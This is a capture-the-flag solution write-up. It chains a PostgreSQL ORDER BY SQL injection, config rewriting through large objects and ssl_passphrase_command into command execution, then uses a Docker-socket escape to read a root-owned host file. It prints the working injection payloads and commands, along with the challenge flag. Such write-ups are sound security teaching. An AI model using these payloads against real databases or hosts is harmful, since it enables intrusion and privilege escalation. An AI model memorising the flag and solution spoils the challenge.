# Kestrel — solution

```
rectf26{0rd3r_by_t0_c0nf1g_t0_d0ck3r_s0ck_r00t}
```

This is a three-link chain modelled on **real, public** research:

1. **SQL injection** in an `ORDER BY` `sort` parameter (error-based exfiltration).
2. **PostgreSQL superuser + reloadable TLS config** → `ssl_passphrase_command`
   command execution as the `postgres` OS user.
3. **Exposed Docker socket** → container escape to root and read the host flag.

Every link is traceable to a public CVE/technique; see References.

---

## 0. The sink

`GET /report` builds a query from two parameters:

```python
query = "SELECT * FROM animals ORDER BY {} {}".format(order, sort)
```

`order` is checked against a whitelist (`id, species, status, note, logged_on`),
but `sort` is concatenated verbatim. A `;` is rejected, so stacked statements
are off the table — the bug is confined to a single `SELECT`, exactly the
constraint that makes the rest of this chain interesting.

Errors are reflected in the HTTP response, which gives us a fast exfiltration
channel:

```
/report?order=id&sort='
ERROR:  unterminated quoted string at or near "'"
```

## 1. Error-based exfiltration

Because the sink is an `ORDER BY`, we can append a second ordering expression
with a comma and force a type error that echoes a subquery result:

```
sort = ,(CASE WHEN ((SELECT CAST(CHR(88)||(SELECT version()) AS NUMERIC))='1')
            THEN species ELSE note END)
```

`CHR(88)` (the letter `X`) guarantees the cast to `NUMERIC` always fails, so the
server responds:

```
ERROR:  invalid input syntax for type numeric: "XPostgreSQL 16.16 ..."
```

The same trick pulls any scalar (config path, OIDs, byte lengths). For multi-row
and binary data we use `string_agg(encode(data,'base64'),'' ORDER BY pageno)` so
the whole result comes back as one clean base64 blob with no embedded quotes.

## 2. Read and rewrite `postgresql.conf` via large objects

The DB role is a superuser, so `lo_import` / `lo_export` / `lo_put` work. These
are *side effects*, so they must run in a request that **succeeds** (the app
commits on success and rolls back on error). Wrap them in a boolean `CASE` that
never errors:

```
sort = ,(CASE WHEN (SELECT lo_import('/var/lib/postgresql/data/postgresql.conf', 40000))='1'
            THEN species ELSE note END)
```

Import the live config into a large object, learn its length with
`octet_length(lo_get(oid))`, then append three lines at the end and `lo_export`
the object back over the config file:

```
ssl_key_file = '/var/lib/postgresql/ssl/server-pass.key'
ssl_passphrase_command_supports_reload = on
ssl_passphrase_command = 'docker run --rm -v /:/host --entrypoint cat web-kestrel-db /host/flag > /tmp/flag 2>/dev/null; chmod 600 /tmp/flag; echo kestrel-pass'
```

The shipped config already has `ssl = on` (a restart-context setting) pointing at
an *unencrypted* key, so the server boots normally. `ssl_passphrase_command` and
`ssl_key_file` are `sighup`-context, so a reload re-reads them.

## 3. Trigger command execution

```
sort = ,(CASE WHEN (SELECT pg_reload_conf())='1' THEN species ELSE note END)
```

On reload, Postgres sees `ssl_key_file` now points at an **encrypted** key and
invokes `ssl_passphrase_command` (because
`ssl_passphrase_command_supports_reload = on`). That command:

1. runs `docker run --rm -v /:/host --entrypoint cat web-kestrel-db /host/flag`,
   mounting the host filesystem and reading the root-only host flag into
   `/tmp/flag` inside the DB container;
2. `echo kestrel-pass`, which is the passphrase of `server-pass.key`, so the
   reload even succeeds cleanly.

## 4. Why the Docker socket is the final link

The flag is a **root-owned `0600` file on the host**, outside every container.
RCE lands as the `postgres` OS user, which cannot read it directly. The DB
container has the host's `/var/run/docker.sock` mounted and the `postgres`
account is in a group with the socket's gid — the classic "Docker socket ==
root" misconfiguration. The `docker run` above is therefore the privilege
escalation, and `cat /host/flag` returns the flag.

## 5. Exfil the flag

Read `/tmp/flag` back out through the same SQLi with
`lo_import('/tmp/flag', oid)` + `string_agg(encode(data,'base64'),'')` and decode.

The full working script is `solve.py`.

---

## References

- Pulse Security, *"SQL Injection and Postgres — An adventure to eventual RCE"*
  (ORDER BY SQLi → error exfil → `query_to_xml` → large objects →
  `ssl_passphrase_command` → RCE): https://pulsesecurity.co.nz/articles/postgres-sqli
- PostgreSQL documentation, large object functions (`lo_import`, `lo_export`,
  `lo_put`, `lo_get`): https://www.postgresql.org/docs/current/lo-funcs.html
- PostgreSQL documentation, `ssl_passphrase_command` /
  `ssl_passphrase_command_supports_reload`:
  https://www.postgresql.org/docs/current/runtime-config-connection.html#GUC-SSL-PASSPHRASE-COMMAND
- PayloadsAllTheThings, *PostgreSQL Injection* (error-based exfil, file read/write,
  command execution primitives):
  https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/PostgreSQL%20Injection.md
- HackTricks, *Docker Breakout / Privilege Escalation* (exposed Docker socket →
  host root): https://book.hacktricks.xyz/linux-hardening/privilege-escalation/docker-security/docker-breakout-privilege-escalation
